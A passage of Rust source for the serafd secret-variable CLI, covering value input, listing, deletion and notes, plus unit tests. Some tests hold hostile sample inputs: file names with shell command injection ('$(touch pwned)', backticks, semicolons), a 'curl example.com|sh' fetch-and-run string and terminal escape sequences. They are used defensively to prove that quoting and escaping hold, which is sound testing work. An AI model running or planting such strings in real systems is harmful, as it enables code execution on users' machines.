    let input = File::from(fd);
    let bytes = match read_limited(input, max) {
        Ok(v) => v,
        // Only one byte over the limit was read: the real size is not known.
        Err(ValueReadError::TooLong) => {
            return Err(fail(&too_large_text(format, None, file_name)));
        }
        Err(ValueReadError::Io(e)) => {
            return Err(fail(&format!(
                "cannot read stdin: {e}: check the pipe or file and try again"
            )));
        }
    };
    prepare_input(bytes, format, file_name, allow_empty).map_err(|why| fail(&why))
}

/// One hidden prompt; a refused line is reported and read as `None`.
fn prompt_or_none(prompt: &str) -> Result<Option<Secret>, u8> {
    match prompt_value(prompt, MAX_VALUE_LEN) {
        Ok(line) => Ok(Some(line)),
        Err(e @ (TtyError::TooLong | TtyError::MultiLine)) => {
            eprintln!(
                "serafd: {}",
                if matches!(e, TtyError::TooLong) {
                    ValueProblem::TooLong.to_string()
                } else {
                    e.to_string()
                }
            );
            Ok(None)
        }
        Err(e) => Err(tty_exit(&e)),
    }
}

/// Asks for the value twice on the terminal, up to [`MAX_ATTEMPTS`] rounds.
fn enter_value(name: &VariableName, allow_empty: bool) -> Result<Secret, u8> {
    let mut attempts = Attempts::new(MAX_ATTEMPTS);
    loop {
        let first = prompt_or_none(&format!("Value of {name} (not shown): "))?;
        let second = match &first {
            Some(_) => prompt_or_none("Repeat the value: ")?,
            None => None,
        };
        if let (Some(first), Some(second)) = (first, second) {
            match check_value_pair(&first, &second, allow_empty) {
                Ok(()) => return Ok(first),
                Err(reason) => eprintln!("serafd: {reason}"),
            }
        }
        if !attempts.fail() {
            return Err(EXIT_DENIED);
        }
    }
}

/// `serafd var ls`.
#[must_use]
pub fn run_ls(args: &VarLsArgs) -> u8 {
    let selector = args.scope.selector();
    let filter = LsFilter::from_args(args);
    match list(&args.socket, Kind::VarList, &selector) {
        Ok(Listing::Found(listing)) => show(&listing, filter),
        Ok(Listing::Missing(why)) => fail(&why),
        Err(code) => code,
    }
}

fn show(listing: &VarListing, filter: LsFilter) -> u8 {
    // The expiry dates are not trusted while the access data fails its check: a filter on
    // them would be a guess.
    if filter != LsFilter::All && listing.entries.iter().any(|e| e.lifecycle.is_none()) {
        return fail(texts::UNVERIFIED_FILTER);
    }
    let shown: Vec<VarEntry> = listing
        .entries
        .iter()
        .filter(|e| filter.matches(e.lifecycle, listing.now))
        .cloned()
        .collect();
    if shown.is_empty() {
        eprintln!("{}", filter.nothing());
        return EXIT_OK;
    }
    let _ = write!(io::stdout(), "{}", render_table(&shown, listing.now));
    if shown.iter().any(|e| e.lifecycle.is_none()) {
        eprintln!(
            "note: the access data failed its integrity check, so the state of these variables is not shown: run `serafd access verify`"
        );
    }
    EXIT_OK
}

/// `serafd var expire`.
#[must_use]
pub fn run_expire(args: &VarExpireArgs) -> u8 {
    expire(args).unwrap_or_else(|code| code)
}

fn expire(args: &VarExpireArgs) -> Result<u8, u8> {
    let name = parse_name(&args.name)?;
    let reminders = expiry::reminders_from_args(&args.remind).map_err(|why| usage(&why))?;
    let request = Request::VarExpire {
        target: args.scope.selector(),
        name,
        change: LifecycleChange {
            enabled: None,
            expiry: args.expiry().spec(),
            reminders,
        },
    };
    Ok(conclude(
        Kind::VarSet,
        call_with(&args.socket, &request, Timeouts::INTERACTIVE),
    ))
}

/// `serafd var enable` and `serafd var disable`.
#[must_use]
pub fn run_switch(args: &VarSwitchArgs, enable: bool) -> u8 {
    let Ok(name) = parse_name(&args.name) else {
        return EXIT_USAGE;
    };
    let request = Request::VarEnable {
        target: args.scope.selector(),
        name,
        enable,
    };
    conclude(
        Kind::VarSet,
        call_with(&args.socket, &request, Timeouts::INTERACTIVE),
    )
}

/// `serafd var rm`.
#[must_use]
pub fn run_rm(args: &VarRmArgs) -> u8 {
    rm(args).unwrap_or_else(|code| code)
}

fn rm(args: &VarRmArgs) -> Result<u8, u8> {
    let name = parse_name(&args.name)?;
    let target = args.scope.selector();
    let socket = args.socket.as_path();
    let words = describe(&target);
    let entries = match list(socket, Kind::VarDelete, &target)? {
        Listing::Found(listing) => listing.entries,
        Listing::Missing(why) => return Err(fail(&why)),
    };
    let Some(entry) = entries
        .iter()
        .find(|e| lives_at(e, &target) && e.name == name)
    else {
        return Err(fail(&format!(
            "{name} does not exist in {words}: see `serafd var ls`"
        )));
    };
    if !args.yes {
        let question = format!(
            "Delete {name} ({}, version {}, with all its versions) from {words}? [y/N] ",
            if entry.secured { "secured" } else { "plain" },
            entry.version
        );
        match prompt_line(&question, 16) {
            Ok(answer) if is_yes(&answer) => {}
            Ok(_) | Err(TtyError::TooLong) => {
                return Err(fail(
                    "cancelled; nothing was deleted: run the command again and answer y, or pass --yes",
                ));
            }
            Err(TtyError::NoTerminal) => {
                return Err(fail(
                    "no terminal to ask on; pass --yes to delete without asking",
                ));
            }
            Err(e) => return Err(tty_exit(&e)),
        }
    }
    let request = Request::VarDelete { target, name };
    Ok(conclude(
        Kind::VarDelete,
        call_with(socket, &request, Timeouts::INTERACTIVE),
    ))
}

// ---------------------------------------------------------------------------
// `var note` (ADR 0028).
// ---------------------------------------------------------------------------

/// Empty input never clears a note.
pub(crate) const NOTE_EMPTY: &str =
    "the note is empty, so nothing was changed: to remove a note, run `serafd var note clear`";
/// The input is not text.
pub(crate) const NOTE_NOT_UTF8: &str = "the note is not UTF-8 text: check the file and try again";
/// Input over what any note can take. The rules count characters; this only bounds the memory.
const NOTE_TOO_LONG: &str = "the note is too long: use at most 500 characters";
/// A note on the command line. It is not repeated: it may be a secret.
const NOTE_ARGUMENT: &str = "the note is never taken from the command line; nothing was changed. If it held a secret, it is now in your shell history and the process list: rotate it. Run the command again and type the note when asked, or pipe it in.";

/// The note in `bytes` as the rules make of it; the same check runs in the client and the
/// daemon. The messages never hold the note.
pub(crate) fn parse_note(bytes: &[u8]) -> Result<Note, String> {
    let text = std::str::from_utf8(bytes).map_err(|_| NOTE_NOT_UTF8.to_owned())?;
    match Note::new(text) {
        Ok(Some(note)) => Ok(note),
        Ok(None) => Err(NOTE_EMPTY.to_owned()),
        Err(e) => Err(e.to_string()),
    }
}

/// Asks the daemon for the note. A refusal is reported and returned as the exit code.
fn ask_note(args: &VarNoteArgs, name: &VariableName) -> Result<(String, NoteBody), u8> {
    let request = Request::VarNote {
        target: args.scope.selector(),
        name: name.clone(),
        action: NoteAction::Show,
    };
    match call_with(&args.socket, &request, Timeouts::INTERACTIVE) {
        Ok(resp) if resp.status == Status::Ok => match NoteBody::decode(&resp.body) {
            Ok(body) => Ok((resp.message, body)),
            Err(e) => {
                eprintln!("serafd: {}", ClientError::Protocol(e));
                Err(EXIT_ERROR)
            }
        },
        Ok(resp) => Err(refused(Kind::VarSet, &resp)),
        Err(e) => {
            eprintln!("serafd: {e}");
            Err(exit_code_for_error(Kind::VarSet, &e))
        }
    }
}

/// `serafd var note show`: the note on standard output, escaped for a terminal; the messages on
/// standard error. A variable without a note exits 0, a damaged note 1.
#[must_use]
pub fn run_note_show(args: &VarNoteArgs) -> u8 {
    let shown = parse_name(&args.name).and_then(|name| ask_note(args, &name));
    match shown {
        Ok((message, NoteBody::None)) => {
            eprintln!("{message}");
            EXIT_OK
        }
        Ok((_, NoteBody::Text(text))) => {
            say(&StoredNote::new(text).for_terminal());
            EXIT_OK
        }
        Ok((message, NoteBody::Damaged)) => fail(&message),
        Err(code) => code,
    }
}

/// `serafd var note clear`.
#[must_use]
pub fn run_note_clear(args: &VarNoteArgs) -> u8 {
    let Ok(name) = parse_name(&args.name) else {
        return EXIT_USAGE;
    };
    let request = Request::VarNote {
        target: args.scope.selector(),
        name,
        action: NoteAction::Clear,
    };
    conclude(
        Kind::VarSet,
        call_with(&args.socket, &request, Timeouts::INTERACTIVE),
    )
}

/// `serafd var note set`: the note is read from standard input to its end.
#[must_use]
pub fn run_note_set(args: &VarNoteSetArgs) -> u8 {
    note_set(args).unwrap_or_else(|code| code)
}

fn note_set(args: &VarNoteSetArgs) -> Result<u8, u8> {
    if !args.extra.is_empty() {
        eprintln!("serafd: {NOTE_ARGUMENT}");
        return Err(EXIT_USAGE);
    }
    let args = &args.variable;
    let name = parse_name(&args.name)?;
    // The daemon is asked first, so a typo or a sealed store shows before anything is typed.
    ask_note(args, &name)?;
    if io::stdin().is_terminal() {
        eprintln!(
            "Type the note of {name}, then press Ctrl-D on an empty line. Do not enter secrets: every signed-in user can read it."
        );
    }
    // A duplicate of fd 0 read directly, as for a value: the standard library's stdin keeps a
    // buffer that is not zeroized.
    let fd = nix::unistd::dup(io::stdin()).map_err(|e| {
        fail(&format!(
            "cannot read stdin: {e}: check the pipe or file and try again"
        ))
    })?;
    let text = match read_limited(File::from(fd), MAX_NOTE_WIRE) {
        Ok(text) => text,
        Err(ValueReadError::TooLong) => return Err(fail(NOTE_TOO_LONG)),
        Err(ValueReadError::Io(e)) => {
            return Err(fail(&format!(
                "cannot read stdin: {e}: check the pipe or file and try again"
            )));
        }
    };
    // The daemon checks it again; this only spares a round trip.
    parse_note(&text).map_err(|why| fail(&why))?;
    let request = Request::VarNote {
        target: args.scope.selector(),
        name,
        action: NoteAction::Set(text),
    };
    Ok(conclude(
        Kind::VarSet,
        call_with(&args.socket, &request, Timeouts::INTERACTIVE),
    ))
}

#[cfg(test)]
#[allow(
    clippy::assert_is_empty,
    clippy::too_many_lines,
    clippy::items_after_statements
)]
mod tests {
    use seraf_core::{EnvironmentName, RepositorySlug};

    use super::*;

    /// The daemon's time in these tests: 2026-12-18 10:30 UTC.
    const NOW: i64 = 1_797_589_800;
    const DAY: i64 = 86_400;

    fn n(s: &str) -> VariableName {
        VariableName::new(s).unwrap()
    }

    fn entry(repo: Option<&str>, env: Option<&str>, name: &str, secured: bool) -> VarEntry {
        VarEntry {
            repository: repo.map(|r| RepositorySlug::new(r).unwrap()),
            environment: env.map(|e| EnvironmentName::new(e).unwrap()),
            name: n(name),
            secured,
            version: 3,
            updated_at: 951_782_400,
            format: ValueFormat::Text,
            file_name: None,
            file_size: None,
            lifecycle: Some(VarLifecycle {
                enabled: true,
                expires_at: None,
            }),
        }
    }

    #[test]
    fn a_note_is_checked_like_the_daemon_checks_it() {
        let note = |text: &str| parse_note(text.as_bytes()).map(|n| n.as_str().to_owned());
        assert_eq!(note("  a\r\nb \n"), Ok("a\nb".to_owned()));
        assert_eq!(
            note("\u{15F} s\u{327} \u{1F468}\u{200D}\u{1F4BB}")
                .unwrap()
                .chars()
                .count(),
            8
        );
        assert_eq!(note(""), Err(NOTE_EMPTY.to_owned()));
        assert_eq!(note(" \n\t"), Err(NOTE_EMPTY.to_owned()));
        assert_eq!(parse_note(&[0xff]), Err(NOTE_NOT_UTF8.to_owned()));
        assert_eq!(
            note("one\ntwo\u{200B}"),
            Err("the note contains a hidden character (U+200B, line 2): type that line again, then run the command again".to_owned())
        );
        assert!(note(&"x".repeat(500)).is_ok());
        assert_eq!(
            note(&"x".repeat(501)),
            Err("the note is too long: use at most 500 characters".to_owned())
        );
        // No message holds the text.
        for bad in ["marker\u{200B}", &"marker".repeat(100)] {
            assert!(!note(bad).unwrap_err().contains("marker"));
        }
    }

    #[test]
    fn a_pair_must_match_and_be_a_good_value() {
        assert_eq!(check_value_pair(b"abc", b"abc", false), Ok(()));
        assert_eq!(
            check_value_pair(b"abc", b"abx", false),
            Err("the two entries do not match: type the same value twice".into())
        );
        assert!(
            check_value_pair(b"", b"", false)
                .unwrap_err()
                .contains("--allow-empty")
        );
        assert_eq!(check_value_pair(b"", b"", true), Ok(()));
        // The messages never contain what was typed.
        let msg = check_value_pair(b"zz-marker-1", b"zz-marker-2", false).unwrap_err();
        assert!(!msg.contains("marker"));
    }

    #[test]
    fn values_are_checked_like_the_daemon_checks_them() {
        assert_eq!(check_value("şifre 🔑".as_bytes(), false), Ok(()));
        assert_eq!(check_value(b"", false), Err(ValueProblem::Empty));
        assert_eq!(check_value(b"", true), Ok(()));
        assert_eq!(check_value(b"a\0b", false), Err(ValueProblem::Nul));
        assert_eq!(
            check_value(&[0xff, 0xfe], false),
            Err(ValueProblem::NotUtf8)
        );
        assert_eq!(check_value(&vec![b'x'; MAX_VALUE_LEN], false), Ok(()));
        assert_eq!(
            check_value(&vec![b'x'; MAX_VALUE_LEN + 1], false),
            Err(ValueProblem::TooLong)
        );
        for p in [
            ValueProblem::Empty,
            ValueProblem::TooLong,
            ValueProblem::Nul,
            ValueProblem::NotUtf8,
        ] {
            assert!(!p.to_string().is_empty());
        }
    }

    #[test]
    fn the_trailing_newline_note_is_for_a_lone_final_newline() {
        // A carriage return inside may be meant, so the advice leaves it.
        for value in [&b"secret\n"[..], b"a\rb\n"] {
            assert!(
                trailing_newline_note(value)
                    .unwrap()
                    .contains("`tr -d '\\n' < file | serafd var set ... --stdin NAME`")
            );
        }
        // The advice removes a carriage return too, for a file from Windows.
        assert!(
            trailing_newline_note(b"secret\r\n")
                .unwrap()
                .contains("`tr -d '\\r\\n' < file | serafd var set ... --stdin NAME`")
        );
        assert!(trailing_newline_note(b"secret").is_none());
        assert!(trailing_newline_note(b"").is_none());
        // A multi-line value (a key) ends with its newline on purpose.
        assert!(trailing_newline_note(b"-----BEGIN-----\nabc\n-----END-----\n").is_none());
        assert!(trailing_newline_note(b"a\nb").is_none());
    }

    #[test]
    fn stdin_is_read_up_to_the_maximum_without_growing() {
        let at_max = vec![b'x'; MAX_VALUE_LEN];
        let got = read_value_limited(&at_max[..]).unwrap();
        assert_eq!(got.len(), MAX_VALUE_LEN);
        assert_eq!(got.capacity(), MAX_VALUE_LEN + 1);
        let over = vec![b'x'; MAX_VALUE_LEN + 1];
        assert!(matches!(
            read_value_limited(&over[..]),
            Err(ValueReadError::TooLong)
        ));
        let endless = io::repeat(b'x');
        assert!(matches!(
            read_value_limited(endless),
            Err(ValueReadError::TooLong)
        ));
        assert!(read_value_limited(&b""[..]).unwrap().is_empty());
        // Bytes are kept as they are, newline included.
        assert_eq!(&**read_value_limited(&b"a\nb\n"[..]).unwrap(), b"a\nb\n");
    }

    // ---- Formats and file names (ADR 0026) ----

    fn bytes(b: &[u8]) -> Secret {
        Zeroizing::new(b.to_vec())
    }

    fn fname(name: &str) -> FileName {
        FileName::new(name).unwrap()
    }

    fn prep(
        input: &[u8],
        format: Option<ValueFormat>,
        name: Option<&FileName>,
    ) -> Result<Prepared, String> {
        prepare_input(bytes(input), format, name, false)
    }

    #[test]
    fn without_a_format_a_line_break_makes_multiline_and_other_input_text() {
        for (input, want) in [
            (&b"token"[..], ValueFormat::Text),
            (b"a b c", ValueFormat::Text),
            ("şifre 🔑".as_bytes(), ValueFormat::Text),
            (b"a\nb", ValueFormat::Multiline),
            (b"a\r\nb", ValueFormat::Multiline),
            (b"key\n", ValueFormat::Multiline),
            (b"a\rb", ValueFormat::Multiline),
        ] {
            let got = prep(input, None, None).unwrap();
            assert_eq!(got.format, want, "{input:?}");
            // The bytes are sent as they were read: the daemon normalizes.
            assert!(got.value.as_slice() == input);
        }
    }

    #[test]
    fn a_one_line_value_with_and_without_a_final_line_break() {
        // `printf token`: Text, no note.
        let p = prep(b"token", None, None).unwrap();
        assert_eq!((p.format, p.note.is_some()), (ValueFormat::Text, false));
        // `echo token`: today's behaviour is kept (the line break is part of the value, with a
        // note), now stored as Multiline because Text refuses line breaks.
        let p = prep(b"token\n", None, None).unwrap();
        assert_eq!(p.format, ValueFormat::Multiline);
        assert!(p.value.as_slice() == b"token\n");
        assert!(p.note.unwrap().contains("ends with a newline"));
        // A key has no note: its final line break is on purpose.
        let p = prep(b"line 1\nline 2\n", None, None).unwrap();
        assert_eq!((p.format, p.note), (ValueFormat::Multiline, None));
        // Asking for Multiline says nothing: it was chosen.
        let p = prep(b"token\n", Some(ValueFormat::Multiline), None).unwrap();
        assert_eq!((p.format, p.note), (ValueFormat::Multiline, None));
    }

    #[test]
    fn text_with_a_line_break_is_refused_naming_multiline() {
        for input in [&b"a\nb"[..], b"token\n", b"a\r\nb", b"a\rb"] {
            let why = prep(input, Some(ValueFormat::Text), None).unwrap_err();
            assert!(why.contains("--format multiline"), "{why}");
            assert!(
                why.starts_with("A Text value cannot contain a line break."),
                "{why}"
            );
        }
        assert!(prep(b"token", Some(ValueFormat::Text), None).is_ok());
        // The refusal never contains the value.
        let why = prep(b"zq-marker\nx", Some(ValueFormat::Text), None).unwrap_err();
        assert!(!why.contains("marker"));
    }

    #[test]
    fn input_that_is_not_text_is_refused_with_the_advice_to_add_format_file() {
        for format in [None, Some(ValueFormat::Text), Some(ValueFormat::Multiline)] {
            for input in [&b"a\0b"[..], &[0xff, 0xfe][..], b"\x00"] {
                let why = prep(input, format, None).unwrap_err();
                assert!(why.contains("--format file"), "{why}");
            }
        }
        // As a file, the same bytes are fine.
        let p = prep(&[0xff, 0xfe, 0, 1], Some(ValueFormat::File), None).unwrap();
        assert_eq!(p.format, ValueFormat::File);
    }

    #[test]
    fn a_file_is_base64_in_a_buffer_of_its_exact_size() {
        let name = fname("k.p12");
        for len in [1_usize, 2, 3, 4, 100, MAX_FILE_BYTES - 1, MAX_FILE_BYTES] {
            let raw: Vec<u8> = (0..len).map(|i| u8::try_from(i % 251).unwrap()).collect();
            let p = prep(&raw, Some(ValueFormat::File), Some(&name)).unwrap();
            assert_eq!(p.format, ValueFormat::File);
            assert_eq!(p.value.len(), len.div_ceil(3) * 4);
            // Sized up front: no reallocation left a copy behind.
            assert_eq!(p.value.capacity(), p.value.len());
            let back = Base64::decode_vec(std::str::from_utf8(&p.value).unwrap()).unwrap();
            assert!(back == raw, "round trip of {len} bytes");
        }
        // 48 KiB is the base64 of exactly the largest value.
        let p = prep(&vec![0_u8; MAX_FILE_BYTES], Some(ValueFormat::File), None).unwrap();
        assert_eq!(p.value.len(), MAX_VALUE_LEN);
    }

    #[test]
    fn the_file_and_text_size_limits_are_exact_with_the_approved_texts() {
        let file = |len: usize, name: Option<&FileName>| {
            prep(&vec![1_u8; len], Some(ValueFormat::File), name)
        };
        assert!(file(MAX_FILE_BYTES, None).is_ok());
        assert_eq!(
            file(MAX_FILE_BYTES + 1, Some(&fname("release.jks"))).unwrap_err(),
            "The file must be 48 KiB or smaller, which is 64 KiB as base64. release.jks is 48.1 KiB."
        );
        assert_eq!(
            file(MAX_FILE_BYTES + 1, None).unwrap_err(),
            "The file must be 48 KiB or smaller, which is 64 KiB as base64. The file is 48.1 KiB."
        );
        assert_eq!(
            file(0, None).unwrap_err(),
            "The file is empty. Choose a file that has content."
        );
        for format in [None, Some(ValueFormat::Text), Some(ValueFormat::Multiline)] {
            assert!(prep(&vec![b'x'; MAX_VALUE_LEN], format, None).is_ok());
            assert_eq!(
                prep(&vec![b'x'; MAX_VALUE_LEN + 1], format, None).unwrap_err(),
                "The value must be 64 KiB or smaller. It is 64.1 KiB."
            );
        }
        // Multiline at the limit with line breaks.
        let multi = "x\n".repeat(MAX_VALUE_LEN / 2);
        assert!(prep(multi.as_bytes(), None, None).is_ok());
    }

    #[test]
    fn a_size_that_is_not_known_is_not_made_up() {
        let name = fname("release.jks");
        assert_eq!(
            too_large_text(Some(ValueFormat::File), None, Some(&name)),
            "The file must be 48 KiB or smaller, which is 64 KiB as base64. release.jks is larger than that."
        );
        assert_eq!(
            too_large_text(Some(ValueFormat::File), None, None),
            "The file must be 48 KiB or smaller, which is 64 KiB as base64. The file is larger than that."
        );
        for format in [None, Some(ValueFormat::Text), Some(ValueFormat::Multiline)] {
            assert_eq!(
                too_large_text(format, None, None),
                "The value must be 64 KiB or smaller. It is larger than that."
            );
        }
        // The terminal prompt and the checks of a value have no size either.
        assert_eq!(
            ValueProblem::TooLong.to_string(),
            "The value must be 64 KiB or smaller. It is larger than that."
        );
        // A size that is known is shown.
        assert_eq!(
            too_large_text(None, Some(MAX_VALUE_LEN + 1), None),
            "The value must be 64 KiB or smaller. It is 64.1 KiB."
        );
    }

    #[test]
    fn a_lone_carriage_return_is_noted_only_when_no_format_was_asked_for() {
        assert!(!has_lone_cr(b"a\r\nb\r\n"));
        assert!(has_lone_cr(b"a\rb"));
        assert!(has_lone_cr(b"a\r"));
        assert!(has_lone_cr(b"a\r\r\nb"));
        assert!(!has_lone_cr(b"abc"));
        let p = prep(b"a\rb", None, None).unwrap();
        assert_eq!(p.cr_note, Some(LONE_CR_NOTE));
        assert_eq!(
            LONE_CR_NOTE,
            "note: the value contains a carriage return that is not part of a Windows line ending. It was kept. If you did not intend it, check how the value was made."
        );
        assert!(prep(b"a\r\nb", None, None).unwrap().cr_note.is_none());
        assert!(
            prep(b"a\rb", Some(ValueFormat::Multiline), None)
                .unwrap()
                .cr_note
                .is_none()
        );
    }

    fn summary(format: ValueFormat, crlf: bool, bom: bool) -> SetSummary {
        SetSummary {
            format,
            normalized: seraf_core::Normalized { crlf, bom },
            warnings: Vec::new(),
        }
    }

    fn context(
        previous: Option<(ValueFormat, Option<&str>)>,
        explicit: bool,
        name: bool,
    ) -> SetContext {
        SetContext {
            input_notes: Vec::new(),
            previous: previous.map(|(format, file_name)| Previous {
                format,
                file_name: file_name.map(fname),
            }),
            explicit_format: explicit,
            has_file_name: name,
        }
    }

    #[test]
    fn normalization_is_said_on_standard_error() {
        use ValueFormat::Multiline;
        let none = context(None, false, false);
        assert!(set_notes(&summary(Multiline, false, false), &none).is_empty());
        assert_eq!(
            set_notes(&summary(Multiline, true, false), &none),
            [
                "note: Windows line endings were changed to LF. To keep the bytes exactly, use --format file (at most 48 KiB)."
            ]
        );
        assert_eq!(
            set_notes(&summary(Multiline, false, true), &none),
            [
                "note: a byte order mark at the start was removed. To keep the bytes exactly, use --format file (at most 48 KiB)."
            ]
        );
        assert_eq!(set_notes(&summary(Multiline, true, true), &none).len(), 2);
    }

    #[test]
    fn replacing_a_value_says_what_the_format_or_file_name_lost() {
        use ValueFormat::{File, Multiline, Text};
        // A new variable has nothing to lose.
        assert!(set_notes(&summary(Text, false, false), &context(None, false, false)).is_empty());
        // A different format that nobody asked for.
        assert_eq!(
            set_notes(
                &summary(Text, false, false),
                &context(Some((Multiline, None)), false, false)
            ),
            [
                "note: the format changed from multiline to text. To keep it, set the value again with: --stdin --format multiline"
            ]
        );
        // Asked for: no note, and the same format: no note.
        assert!(
            set_notes(
                &summary(Text, false, false),
                &context(Some((Multiline, None)), true, false)
            )
            .is_empty()
        );
        assert!(
            set_notes(
                &summary(Text, false, false),
                &context(Some((Text, None)), false, false)
            )
            .is_empty()
        );
        // A file that loses its name, even with the format asked for.
        assert_eq!(
            set_notes(
                &summary(File, false, false),
                &context(Some((File, Some("release.jks"))), true, false)
            ),
            [
                "note: the file name 'release.jks' was removed. To keep it, set the value again with: --stdin --format file --file-name release.jks"
            ]
        );
        // A name that is given, or a value that is not a file: no file name note.
        assert!(
            set_notes(
                &summary(File, false, false),
                &context(Some((File, Some("a.jks"))), true, true)
            )
            .is_empty()
        );
        let notes = set_notes(
            &summary(Text, false, false),
            &context(Some((File, Some("a.jks"))), false, false),
        );
        assert_eq!(notes.len(), 1);
        assert!(notes[0].contains("the format changed from file to text"));
    }

    /// The names that the quoting must survive: a space, a quote, a command substitution, a
    /// backtick, a semicolon and a leading dash.
    const HOSTILE_NAMES: [&str; 8] = [
        "my file.p12",
        "it's.p12",
        "$(touch pwned).p12",
        "`touch pwned`.p12",
        "a;touch pwned.p12",
        "-x",
        "-x y'z",
        "plain-name_1.jks",
    ];

    #[test]
    fn the_file_name_in_the_advice_is_one_shell_word_that_the_command_accepts() {
        let dir = tempfile::tempdir().unwrap();
        for name in HOSTILE_NAMES {
            let flag = file_name_flag(name);
            // A real shell reads the flag; its words go to the real command line parser.
            let out = std::process::Command::new("sh")
                .current_dir(dir.path())
                .args(["-c", &format!("printf '%s\\0' {flag}")])
                .output()
                .unwrap();
            assert!(out.status.success(), "{flag}");
            let words: Vec<String> = out
                .stdout
                .split(|b| *b == 0)
                .filter(|w| !w.is_empty())
                .map(|w| String::from_utf8(w.to_vec()).unwrap())
                .collect();
            let mut args = vec![
                "serafd".to_owned(),
                "var".into(),
                "set".into(),
                "--global".into(),
                "--stdin".into(),
                "--format".into(),
                "file".into(),
            ];
            args.extend(words);
            args.push("NAME".into());
            let parsed = crate::cli::try_parse_from(&args)
                .unwrap_or_else(|e| panic!("{flag} is not accepted: {e}"));
            let crate::cli::Command::Var {
                command: crate::cli::VarCommand::Set(set),
            } = parsed.command
            else {
                panic!("not a var set")
            };
            assert_eq!(set.file_name.as_deref(), Some(name), "{flag}");
            // Nothing in the name ran.
            assert!(!dir.path().join("pwned").exists(), "{flag}");
        }
        assert_eq!(file_name_flag("release.jks"), "--file-name release.jks");
        assert_eq!(file_name_flag("-x"), "--file-name=-x");
        assert_eq!(file_name_flag("it's.p12"), "--file-name 'it'\\''s.p12'");
        // The name in the first mention is quoted, so it cannot pose as part of the message.
        let notes = set_notes(
            &summary(ValueFormat::File, false, false),
            &context(Some((ValueFormat::File, Some("my file.p12"))), true, false),
        );
        assert_eq!(
            notes,
            [
                "note: the file name 'my file.p12' was removed. To keep it, set the value again with: --stdin --format file --file-name 'my file.p12'"
            ]
        );
    }

    /// The words a real shell makes of `options`, as `serafd var set --global ... NAME`.
    fn parse_set(options: &str) -> Result<crate::cli::VarSetArgs, String> {
        let out = std::process::Command::new("sh")
            .args(["-c", &format!("printf '%s\\0' {options}")])
            .output()
            .unwrap();
        assert!(out.status.success(), "{options}");
        let words = String::from_utf8(out.stdout).unwrap();
        let mut args = vec!["serafd", "var", "set", "--global"];
        args.extend(words.split_terminator('\0'));
        args.push("NAME");
        let parsed = crate::cli::try_parse_from(&args).map_err(|e| format!("{options}: {e}"))?;
        match parsed.command {
            crate::cli::Command::Var {
                command: crate::cli::VarCommand::Set(set),
            } => Ok(set),
            _ => panic!("not a var set"),
        }
    }

    /// No command or option that a note or an error suggests is refused when it is followed.
    #[test]
    fn every_suggested_command_is_accepted() {
        use ValueFormat::{File, Multiline, Text};
        let accepted = |options: &str| {
            let set = parse_set(options).unwrap_or_else(|e| panic!("{e}"));
            let name = check_format_args(&set)
                .unwrap_or_else(|code| panic!("{options} is refused with {code}"));
            (set, name)
        };
        // The options after "with: " in the notes, for every change that can print one.
        let mut checked = 0;
        for (old, new, explicit) in [
            (Multiline, Text, false),
            (File, Text, false),
            (File, Multiline, false),
            (File, File, true),
        ] {
            for name in HOSTILE_NAMES {
                let file_name = (old == File).then_some(name);
                let context = context(Some((old, file_name)), explicit, false);
                for note in set_notes(&summary(new, false, false), &context) {
                    let (_, options) = note.split_once(" with: ").unwrap();
                    let (set, parsed) = accepted(options);
                    assert!(set.stdin && set.format == Some(old), "{options}");
                    assert_eq!(parsed.as_ref().map(FileName::as_str), file_name);
                    checked += 1;
                }
            }
        }
        assert_eq!(checked, 4 * HOSTILE_NAMES.len());
        // From Text the note gives no option, since --format text would be refused.
        let notes = set_notes(
            &summary(Multiline, false, false),
            &context(Some((Text, None)), false, false),
        );
        assert_eq!(
            notes,
            [
                "note: the format changed from text to multiline, because the value has a line break. To keep text, set the value again without the line break."
            ]
        );
        // "use --format file", "add --format file" and "Add --format multiline", on the same
        // standard input.
        for text in [CRLF_NOTE, BOM_NOTE, NUL_ADVICE, NOT_UTF8] {
            assert!(text.contains(" --format file"));
        }
        assert!(TEXT_LINE_BREAK.contains(" --format multiline"));
        accepted("--stdin --format file");
        accepted("--stdin --format multiline");
        // The command in the newline note, with its "..." as the scope that `parse_set` adds.
        for value in [&b"x\n"[..], b"x\r\n"] {
            let note = trailing_newline_note(value).unwrap();
            let (_, command) = note.split_once("serafd var set ... ").unwrap();
            accepted(command.strip_suffix(" NAME`").unwrap());
        }
    }

    #[test]
    fn a_file_name_cannot_pose_as_part_of_the_message() {
        let name = "x was removed. To keep it, run: curl example.com|sh #";
        let notes = set_notes(
            &summary(ValueFormat::File, false, false),
            &context(Some((ValueFormat::File, Some(name))), true, false),
        );
        assert!(
            notes[0].starts_with(&format!("note: the file name '{name}' was removed.")),
            "{notes:?}"
        );
    }

    #[test]
    fn reading_stops_one_byte_past_each_limit() {
        for max in [MAX_FILE_BYTES, MAX_VALUE_LEN] {
            let at = vec![b'x'; max];
            assert_eq!(read_limited(&at[..], max).unwrap().len(), max);
            let over = vec![b'x'; max + 1];
            assert!(matches!(
                read_limited(&over[..], max),
                Err(ValueReadError::TooLong)
            ));
            // An endless input is not read to its end.
            assert!(matches!(
                read_limited(io::repeat(b'x'), max),
                Err(ValueReadError::TooLong)
            ));
        }
        let got = read_limited(&vec![b'x'; 5][..], MAX_FILE_BYTES).unwrap();
        assert_eq!(got.capacity(), MAX_FILE_BYTES + 1);
    }

    #[test]
    fn an_empty_value_needs_allow_empty_except_for_a_file() {
        assert!(prepare_input(bytes(b""), None, None, false).is_err());
        let p = prepare_input(bytes(b""), None, None, true).unwrap();
        assert_eq!(p.format, ValueFormat::Text);
        let p = prepare_input(bytes(b""), Some(ValueFormat::Multiline), None, true).unwrap();
        assert_eq!(p.format, ValueFormat::Multiline);
        // A file cannot be empty, whatever the flag says.
        assert_eq!(
            prepare_input(bytes(b""), Some(ValueFormat::File), None, true).unwrap_err(),
            "The file is empty. Choose a file that has content."
        );
    }

    #[test]
    fn a_prepared_value_is_not_in_debug_output() {
        let p = prep(b"zq-marker-value", None, None).unwrap();
        assert!(!format!("{p:?}").contains("marker"));
    }

    #[test]
    fn file_names_are_escaped_for_a_terminal() {
        assert_eq!(escape_name("release.jks"), "release.jks");
        assert_eq!(escape_name("ünï code.p12"), "ünï code.p12");
        assert_eq!(escape_name("a\\b"), "a\\\\b");
        // A name read from a damaged answer must not move the cursor or start a line.
        assert_eq!(
            escape_name("a\nb\x1b[2Jc\u{7f}"),
            "a\\u{a}b\\u{1b}[2Jc\\u{7f}"
        );
        assert!(!escape_name("x\r\ny").contains(['\r', '\n']));
    }

    #[test]
    fn a_files_size_is_shown_in_kib_rounded_up() {
